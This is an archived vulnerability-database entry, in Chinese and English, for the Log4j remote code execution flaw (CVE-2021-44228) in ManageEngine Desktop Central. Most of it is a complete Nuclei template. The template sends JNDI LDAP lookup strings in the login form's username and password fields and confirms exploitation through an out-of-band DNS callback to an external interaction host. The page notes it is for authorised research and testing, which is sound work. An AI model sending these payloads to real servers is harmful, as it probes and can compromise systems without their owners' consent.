---
title: 'manage-engine-dc-log4j-rce: Manage Engine Desktop Central - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: zohocorp
product: Manage Engine Desktop Central
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/manage-engine-dc-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/bpOezfBVxrU1bWsDX4UXz0r0VkB9HTGUsnZNltja93QjIU_o1UomOmEgoGvx7scl1cqlQO0wyR2w2qDsLNFWIB8WecZj9_hfcMw18n4-e-0FzaGE1vsp0uDET7XeEAwdHkYCxXaTlHzhH5zL
references:
- https://www.manageengine.com/products/desktop-central/cve-2021-44228.html
- https://pitstop.manageengine.com/portal/en/community/topic/log4j-security-issue
- https://www.manageengine.com/products/desktop-central/log4shell-mitigation.html
- https://cve.imfht.com/poc_detail/7b16c20101e2d240a56ccdbe6117dd796e3c76a3
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/manage-engine-dc-log4j-rce.yaml
- https://pitstop.manageengine.com/portal/en/community/topic/log4j2
- https://www.manageengine.com/log-management/cyber-security/log4j-attack.html
---

# manage-engine-dc-log4j-rce: Manage Engine Desktop Central - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bpOezfBVxrU1bWsDX4UXz0r0VkB9HTGUsnZNltja93QjIU_o1UomOmEgoGvx7scl1cqlQO0wyR2w2qDsLNFWIB8WecZj9_hfcMw18n4-e-0FzaGE1vsp0uDET7XeEAwdHkYCxXaTlHzhH5zL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Manage Engine Desktop Central
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Manage Engine Endpoint Central (formerly Desktop Central) is susceptible to Log4j JNDI remote code execution. Endpoint Central is a Unified Endpoint Management (UEM) & Endpoint protection suite that helps manage and secure various network devices

## PoC

```yaml
id: manage-engine-dc-log4j-rce

info:
  name: Manage Engine Desktop Central - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Manage Engine Endpoint Central (formerly Desktop Central) is susceptible to Log4j JNDI remote code execution. Endpoint Central is a Unified Endpoint Management (UEM) & Endpoint protection suite that helps manage and secure various network devices
  reference:
    - https://pitstop.manageengine.com/portal/en/community/topic/log4j-security-issue
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:zohocorp:manageengine_desktop_central:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"ManageEngine Desktop Central"
    product: manageengine_desktop_central
    vendor: zohocorp
  tags: cve,cve2021,rce,jndi,log4j,manage,engine,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /two_fact_auth HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/configurations
        Content-Type: application/x-www-form-urlencoded

        j_username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&j_password=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&otpTimeout=7&browserLocale=en_us&cacheNum=4&csrfPreventionSaltForFlashMessage=

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output

    extractors:
      - type: kval
        kval:
          - interactsh_ip # Print remote interaction IP in output

      - type: regex
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print injection point in output
        part: interactsh_request

      - type: regex
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output
        part: interactsh_request
# digest: 4a0a004730450221008c7e99b73dc96a0937e78c9257d9f8f0116d67c34f134007ed65b22cae0a6b4402207b4df2573649cfbdfbae4b59af4abebaf1d88f0b421e404fab3ff1efbd6b10f5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_manage-engine-dc-log4j-rce-manage-engine-desktop-central-remote-code-execution-apache-log4.yaml`](../../pocs/2025/2025_manage-engine-dc-log4j-rce-manage-engine-desktop-central-remote-code-execution-apache-log4.yaml)


## 参考链接

- https://www.manageengine.com/products/desktop-central/cve-2021-44228.html
- https://pitstop.manageengine.com/portal/en/community/topic/log4j-security-issue
- https://www.manageengine.com/products/desktop-central/log4shell-mitigation.html
- https://cve.imfht.com/poc_detail/7b16c20101e2d240a56ccdbe6117dd796e3c76a3
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/manage-engine-dc-log4j-rce.yaml
- https://pitstop.manageengine.com/portal/en/community/topic/log4j2
- https://www.manageengine.com/log-management/cyber-security/log4j-attack.html
